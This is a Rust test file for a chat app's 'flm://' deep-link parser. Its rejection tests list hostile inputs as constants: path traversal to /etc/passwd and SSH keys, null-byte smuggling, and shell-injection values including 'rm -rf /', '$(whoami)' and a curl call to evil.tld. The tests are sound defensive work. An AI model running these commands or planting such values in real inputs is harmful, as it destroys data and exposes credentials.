// verification-level: V5
#![forbid(unsafe_code)]
//! Integration tests for the `flm://` custom URL scheme & deep-link parser (`L84.I.3`).
#![cfg(test)]

use std::path::PathBuf;

use flm_chat::deeplink::{DeepLinkError, FlmDeepLink, parse_flm_deeplink};

const URI_VALID_CHAT: &str = "flm://chat?prompt=Explain%20the%20radix%20KV%20cache";
const EXPECTED_CHAT_PROMPT: &str = "Explain the radix KV cache";
const URI_VALID_OPEN_WITH_LINE: &str = "flm://open?file=/workspace/src/main.rs&line=42";
const EXPECTED_OPEN_PATH_MAIN: &str = "/workspace/src/main.rs";
const URI_VALID_OPEN_NO_LINE: &str = "flm://open?file=/workspace/Cargo.toml";
const EXPECTED_OPEN_PATH_CARGO: &str = "/workspace/Cargo.toml";
const URI_VALID_PRESET: &str = "flm://preset?id=edge0-8b-coder";
const EXPECTED_PRESET_ID: &str = "edge0-8b-coder";

const TRAVERSAL_CASES: &[&str] = &[
    "flm://open?file=./test/../../../etc/passwd",
    "flm://open?file=/workspace/./test/../../../etc/passwd",
    "flm://open?file=/workspace/./etc/passwd",
    "flm://open?file=/workspace/../etc/passwd&line=1",
    "flm://open?file=../../etc/shadow",
    "flm://open?file=/workspace/%2e%2e/secrets.txt",
    "flm://open?file=~/secrets/id_rsa",
    "flm://open?file=C:\\Windows\\System32\\cmd.exe",
    "flm://preset?id=../evil",
    "flm://preset?id=./test/../../../etc/passwd",
];

const URI_RELATIVE_PATH: &str = "flm://open?file=relative/path/main.rs";

const NULL_BYTE_CASES: &[&str] = &[
    "flm://open?file=/workspace/main.rs%00.txt",
    "flm://chat?prompt=hello\0world",
    "flm://preset?id=coder%00",
];

const SHELL_INJECTION_CASES: &[&str] = &[
    "flm://open?file=/workspace/main.rs;rm%20-rf%20/",
    "flm://open?file=/workspace/$(whoami).rs",
    "flm://open?file=/workspace/`id`.rs",
    "flm://preset?id=coder;cat%20/etc/passwd",
    "flm://preset?id=coder|sh",
    "flm://chat?prompt=hello;$(curl%20http://evil.tld)",
];

const ROUND_TRIP_CHAT_PROMPT: &str = "Summarize recent commits";
const ROUND_TRIP_OPEN_PATH: &str = "/usr/local/src/lib.rs";
const ROUND_TRIP_PRESET_ID: &str = "assistant_v2.1";

#[test]
fn parses_valid_chat_open_and_preset_deeplinks() {
    let chat = parse_flm_deeplink(URI_VALID_CHAT).expect("valid chat deeplink must parse");
    assert_eq!(
        chat,
        FlmDeepLink::Chat {
            prompt: EXPECTED_CHAT_PROMPT.to_owned(),
        }
    );

    let open = parse_flm_deeplink(URI_VALID_OPEN_WITH_LINE)
        .expect("valid open deeplink with line must parse");
    assert_eq!(
        open,
        FlmDeepLink::Open {
            file: PathBuf::from(EXPECTED_OPEN_PATH_MAIN),
            line: Some(42),
        }
    );

    let open_no_line = parse_flm_deeplink(URI_VALID_OPEN_NO_LINE)
        .expect("valid open deeplink without line must parse");
    assert_eq!(
        open_no_line,
        FlmDeepLink::Open {
            file: PathBuf::from(EXPECTED_OPEN_PATH_CARGO),
            line: None,
        }
    );

    let preset = parse_flm_deeplink(URI_VALID_PRESET).expect("valid preset deeplink must parse");
    assert_eq!(
        preset,
        FlmDeepLink::Preset {
            id: EXPECTED_PRESET_ID.to_owned(),
        }
    );
}

#[test]
fn rejects_path_traversal_null_bytes_and_shell_injection() {
    for &uri in TRAVERSAL_CASES {
        let err = parse_flm_deeplink(uri).expect_err("traversal payload must be rejected");
        assert!(
            matches!(err, DeepLinkError::PathTraversal { .. }),
            "expected PathTraversal for {uri}, got {err:?}"
        );
    }

    let relative_err =
        parse_flm_deeplink(URI_RELATIVE_PATH).expect_err("relative file path must be rejected");
    assert!(matches!(
        relative_err,
        DeepLinkError::RelativeFilePath { .. }
    ));

    for &uri in NULL_BYTE_CASES {
        let err = parse_flm_deeplink(uri).expect_err("null byte payload must be rejected");
        assert_eq!(err, DeepLinkError::NullByte);
    }

    for &uri in SHELL_INJECTION_CASES {
        let err = parse_flm_deeplink(uri).expect_err("shell injection payload must be rejected");
        assert!(
            matches!(err, DeepLinkError::ShellInjectionDetected { .. }),
            "expected ShellInjectionDetected for {uri}, got {err:?}"
        );
    }
}

#[test]
fn round_trips_formatted_deeplink_uris() {
    let links = [
        FlmDeepLink::Chat {
            prompt: ROUND_TRIP_CHAT_PROMPT.to_owned(),
        },
        FlmDeepLink::Open {
            file: PathBuf::from(ROUND_TRIP_OPEN_PATH),
            line: Some(128),
        },
        FlmDeepLink::Preset {
            id: ROUND_TRIP_PRESET_ID.to_owned(),
        },
    ];
    for link in links {
        let formatted = link.to_uri_string();
        let reparsed = FlmDeepLink::parse(&formatted).expect("formatted URI must re-parse");
        assert_eq!(reparsed, link);
    }
}
